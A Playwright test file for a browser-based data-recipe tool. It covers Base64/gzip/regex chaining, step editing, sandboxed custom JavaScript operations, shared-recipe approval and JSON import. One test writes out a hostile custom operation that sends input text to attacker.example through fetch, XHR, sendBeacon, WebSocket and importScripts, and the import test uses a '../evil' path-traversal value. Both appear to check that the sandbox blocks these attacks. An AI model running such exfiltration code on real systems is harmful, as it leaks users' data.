import { createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import { expect, test, type Page } from '@playwright/test';

// The recipe workshop in a real browser: the bake runs in its worker, custom operations in the
// JS sandbox (a blob: worker in a null-origin frame the page makes when the recipe worker asks). Fixtures are made
// here: a fictitious log line, gzipped, then Base64-encoded.

const LOG = 'user=alice ok\nuser=bob token=ftf_recipe_7c1d ok\nuser=carol ok\n';
const SAMPLE = gzipSync(Buffer.from(LOG)).toString('base64');

const output = (page: Page) => page.locator('.rw-pane-out .rw-outbody');
const steps = (page: Page) => page.locator('.rw-step');

/** Open the workshop, recording page errors and every request that leaves the app's origin. */
async function open(page: Page, baseURL: string | undefined, hash = '#/recipe') {
  const origin = new URL(baseURL ?? 'http://localhost:4173/').origin;
  const errors: string[] = [];
  const offsite: string[] = [];
  const routed: string[] = [];
  page.on('pageerror', (e) => errors.push(e.message));
  page.context().on('request', (r) => {
    const url = r.url();
    if (!url.startsWith('blob:') && !url.startsWith('data:') && new URL(url).origin !== origin) {
      offsite.push(url);
    }
  });
  await page.route(
    (url) => url.origin !== origin && url.protocol.startsWith('http'),
    (route) => {
      routed.push(route.request().url());
      return route.abort();
    },
  );
  await page.goto(`./${hash}`);
  await expect(page.locator('.rw-title')).toBeVisible();
  return { errors, offsite, routed };
}

/** Search an operation and add it with Enter. */
async function add(page: Page, query: string) {
  const search = page.locator('.rw-search');
  await search.fill(query);
  await search.press('Enter');
}

async function buildChain(page: Page) {
  await page.locator('.rw-input').fill(SAMPLE);
  await add(page, 'From Base64');
  await add(page, 'Gunzip');
  await add(page, 'Regex Extract');
  const regex = steps(page).nth(2);
  await regex.getByLabel('Pattern').fill('token=(\\w+)');
  await regex.getByLabel('Group (0 = whole match)').fill('1');
}

/** Create a custom operation through the editor. */
async function createOp(page: Page, name: string, code: string) {
  await page.locator('.rw-search').fill('');
  await page.getByRole('button', { name: 'New operation…' }).click();
  const dialog = page.locator('.rw-dialog');
  await dialog.getByLabel('Name', { exact: true }).fill(name);
  await dialog.locator('.rw-code-edit').fill(code);
  await dialog.getByRole('button', { name: 'Save' }).click();
  await expect(dialog).toBeHidden();
}

const ROT13 = `return text.replace(/[a-z]/gi, function (c) {
  var base = c <= 'Z' ? 65 : 97;
  return String.fromCharCode(base + (c.charCodeAt(0) - base + 13) % 26);
});`;

test('base64 → gunzip → regex gives the token, and each step can be inspected', async ({
  page,
  baseURL,
}) => {
  const w = await open(page, baseURL);
  await buildChain(page);
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');
  await expect(page.locator('.rw-status')).toContainText('3 steps');
  // Step-through: the output of step 2 is the decompressed log.
  await steps(page).nth(1).getByTitle("Show this step's output").click();
  await expect(page.locator('.rw-pane-out .out-label')).toHaveText('Output of step 2: Gunzip');
  await expect(output(page)).toContainText('user=carol ok');
  // Same bytes in the hex view.
  await page.getByRole('button', { name: 'Hex', exact: true }).last().click();
  await expect(output(page)).toContainText('75 73 65 72 3d 61 6c 69');
  await page.getByRole('button', { name: 'Show final output' }).click();
  await expect(output(page)).toContainText('66 74 66 5f');
  expect(w.errors).toEqual([]);
});

test('disabling, duplicating and reordering steps recompute the output', async ({
  page,
  baseURL,
}) => {
  const w = await open(page, baseURL);
  await buildChain(page);
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');

  // Disable the regex: the output is the whole log.
  await steps(page).nth(2).getByRole('button', { name: 'Disable this step' }).click();
  await expect(output(page)).toContainText('user=alice ok');
  await expect(steps(page).nth(2).locator('.rw-badge')).toHaveText('disabled');
  await steps(page).nth(2).getByRole('button', { name: 'Enable this step' }).click();
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');

  // Move Gunzip above From Base64 with the keyboard: it fails, the recipe stays as it is.
  await steps(page).nth(1).focus();
  await page.keyboard.press('Alt+ArrowUp');
  await expect(steps(page).nth(0)).toContainText('Gunzip');
  await expect(steps(page).nth(0).locator('.rw-step-error')).toContainText('gzip');
  await expect(steps(page).nth(1).locator('.rw-badge')).toHaveText('not run');
  await expect(page.locator('.rw-status')).toContainText('step 1 failed');
  await expect(steps(page)).toHaveCount(3);
  // Put it back with the button.
  await steps(page).nth(0).getByRole('button', { name: 'Move down' }).click();
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');

  // Duplicate the last step: a regex on its own output finds nothing more.
  await steps(page).nth(2).getByRole('button', { name: 'Duplicate this step' }).click();
  await expect(steps(page)).toHaveCount(4);
  await expect(page.locator('.rw-status')).toContainText('4 steps');
  expect(w.errors).toEqual([]);
});

test('a home-made ROT13 operation is created and chained', async ({ page, baseURL }) => {
  const w = await open(page, baseURL);
  await buildChain(page);
  await createOp(page, 'My ROT13', ROT13);
  await expect(steps(page)).toHaveCount(4);
  await expect(steps(page).nth(3)).toContainText('My ROT13');
  await expect(output(page)).toHaveText('sgs_erpvcr_7p1q');
  // It is listed with the others and can be chained again: ROT13 twice is the identity.
  await add(page, 'My ROT13');
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');
  expect(w.offsite).toEqual([]);
  expect(w.errors).toEqual([]);
});

test('a hostile custom operation is blocked: no request, no access to the app', async ({
  page,
  baseURL,
}) => {
  const w = await open(page, baseURL);
  await page.evaluate(() => {
    document.cookie = 'ftf_canary=page-secret';
    localStorage.setItem('ftf_canary', 'page-secret');
  });
  await page.locator('.rw-input').fill('secret input');
  await createOp(
    page,
    'Exfiltrate',
    `fetch('https://attacker.example/a?d=' + encodeURIComponent(text));
var x = new XMLHttpRequest(); x.open('POST', 'https://attacker.example/x'); x.send(text);
try { navigator.sendBeacon('https://attacker.example/b', text); } catch (e) {}
try { new WebSocket('wss://attacker.example/s'); } catch (e) {}
try { importScripts('https://attacker.example/i.js'); } catch (e) {}
try { Object.getPrototypeOf(self).fetch.call(self, 'https://attacker.example/proto'); } catch (e) {}
try { indexedDB.open('ftf'); } catch (e) {}
return text;`,
  );
  const step = steps(page).first();
  await expect(step.locator('.rw-step-error')).toContainText('Blocked by the sandbox', {
    timeout: 10_000,
  });
  await expect(step.locator('.rw-step-error')).toContainText('attacker.example');

  // Whatever it reads of "the app" is the sandbox's own empty world.
  await createOp(
    page,
    'Snoop',
    `return [typeof localStorage, typeof sessionStorage, String(self.document && self.document.cookie),
  typeof parent, typeof top, typeof opener].join('|');`,
  );
  // The hostile step failed, so disable it to see what the second one reads.
  await step.getByRole('button', { name: 'Disable this step' }).click();
  await expect(output(page)).toHaveText('undefined|undefined||undefined|undefined|undefined');

  await page.waitForTimeout(500);
  expect(w.offsite).toEqual([]);
  expect(w.routed).toEqual([]);
  expect(w.errors).toEqual([]);
  // The page's own data is untouched.
  expect(await page.evaluate(() => localStorage.getItem('ftf_canary'))).toBe('page-secret');
});

test('an infinite loop in a custom operation is stopped and the rest keeps working', async ({
  page,
  baseURL,
}) => {
  const w = await open(page, baseURL);
  await page.locator('.rw-input').fill('abc');
  await createOp(page, 'Spin', 'for (;;) {}');
  await expect(steps(page).first().locator('.rw-step-error')).toContainText('Stopped after 3 s', {
    timeout: 10_000,
  });
  await steps(page).first().getByRole('button', { name: 'Disable this step' }).click();
  await add(page, 'To Upper Case');
  await expect(output(page)).toHaveText('ABC');
  expect(w.errors).toEqual([]);
});

test('a big input bakes in the worker without freezing the page', async ({ page, baseURL }) => {
  const w = await open(page, baseURL);
  const big = Buffer.alloc(8 * 1024 * 1024);
  for (let i = 0; i < big.length; i++) big[i] = (i * 31 + (i >> 9)) & 0xff;
  await page.locator('.rw-pane-in input[type=file]').setInputFiles({
    name: 'big.bin',
    mimeType: 'application/octet-stream',
    buffer: big,
  });
  await expect(page.locator('.rw-file')).toContainText('big.bin');
  // Watch from here: handing the 8 MiB file to the page (a test-harness step) is not the app.
  await page.evaluate(() => {
    const win = window as unknown as { __long: number[] };
    win.__long = [];
    new PerformanceObserver((list) => {
      for (const e of list.getEntries()) win.__long.push(Math.round(e.duration));
    }).observe({ type: 'longtask', buffered: false });
  });
  await add(page, 'XOR');
  await steps(page).first().getByLabel('Key', { exact: true }).fill('2a');
  await add(page, 'Gzip');
  await add(page, 'Gunzip');
  await add(page, 'Hash');
  await expect(page.locator('.rw-status')).toContainText(/4 steps · baked in/, { timeout: 30_000 });
  const xored = Buffer.from(big.map((b) => b ^ 0x2a));
  await expect(output(page)).toHaveText(createHash('sha256').update(xored).digest('hex'));
  // Gzip then Gunzip is the identity: the hash is that of the XORed data, whole.
  await steps(page).nth(2).getByTitle("Show this step's output").click();
  await expect(page.locator('.rw-pane-out .out-head .fine')).toHaveText('8.00 MiB');
  // While it baked the page kept answering: no task long enough to be a freeze.
  const long = await page.evaluate(() => (window as unknown as { __long: number[] }).__long);
  expect(long.filter((d) => d > 250)).toEqual([]);
  expect(w.errors).toEqual([]);
});

test('the recipe in the URL reloads identically; shared custom code waits for approval', async ({
  page,
  baseURL,
  browser,
}) => {
  await open(page, baseURL);
  await buildChain(page);
  await createOp(page, 'My ROT13', ROT13);
  await steps(page).nth(1).getByRole('button', { name: 'Disable this step' }).click();
  await steps(page).nth(1).getByRole('button', { name: 'Enable this step' }).click();
  await expect(output(page)).toHaveText('sgs_erpvcr_7p1q');
  const link = page.url();
  expect(link).toMatch(/#\/recipe\/[A-Za-z0-9_-]+$/);

  // Same browser: the op is in this browser's library, so it runs as soon as the page loads.
  const same = await page.context().newPage();
  await same.goto(link);
  await expect(same.locator('.rw-step')).toHaveCount(4);
  await expect(same.locator('.rw-input')).toHaveValue(SAMPLE);
  await expect(same.locator('.rw-step').nth(2).getByLabel('Pattern')).toHaveValue('token=(\\w+)');
  await expect(same.locator('.rw-pane-out .rw-outbody')).toHaveText('sgs_erpvcr_7p1q');

  // Another browser (fresh storage): the custom op is shown, not run, until approved.
  const other = await browser.newContext();
  const fresh = await other.newPage();
  await fresh.goto(link);
  await expect(fresh.locator('.rw-review')).toContainText('This recipe contains custom JavaScript');
  await expect(fresh.locator('.rw-step').nth(3).locator('.rw-step-error')).toContainText(
    'not approved',
  );
  await fresh.locator('.rw-review summary').click();
  await expect(fresh.locator('.rw-review .rw-code')).toContainText('String.fromCharCode');
  await fresh.getByRole('button', { name: 'I have read the code: run it' }).click();
  await expect(fresh.locator('.rw-review')).toBeEmpty();
  await expect(fresh.locator('.rw-pane-out .rw-outbody')).toHaveText('sgs_erpvcr_7p1q');
  await other.close();
});

test('export and import JSON; a malformed file is refused with a reason', async ({
  page,
  baseURL,
}) => {
  await open(page, baseURL);
  await buildChain(page);
  const download = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Export JSON' }).click();
  const file = await (await download).path();
  await page.getByRole('button', { name: 'Clear recipe' }).click();
  await expect(steps(page)).toHaveCount(0);

  const importer = page.locator('input[type=file][accept*=json]');
  await importer.setInputFiles({
    name: 'bad.json',
    mimeType: 'application/json',
    buffer: Buffer.from('{"format":"ftf-recipe","version":1,"steps":[{"op":"../evil"}]}'),
  });
  await expect(page.getByRole('alert').first()).toContainText('Import failed');
  await importer.setInputFiles(file);
  await expect(steps(page)).toHaveCount(3);
  await expect(output(page)).toHaveText('ftf_recipe_7c1d');
});
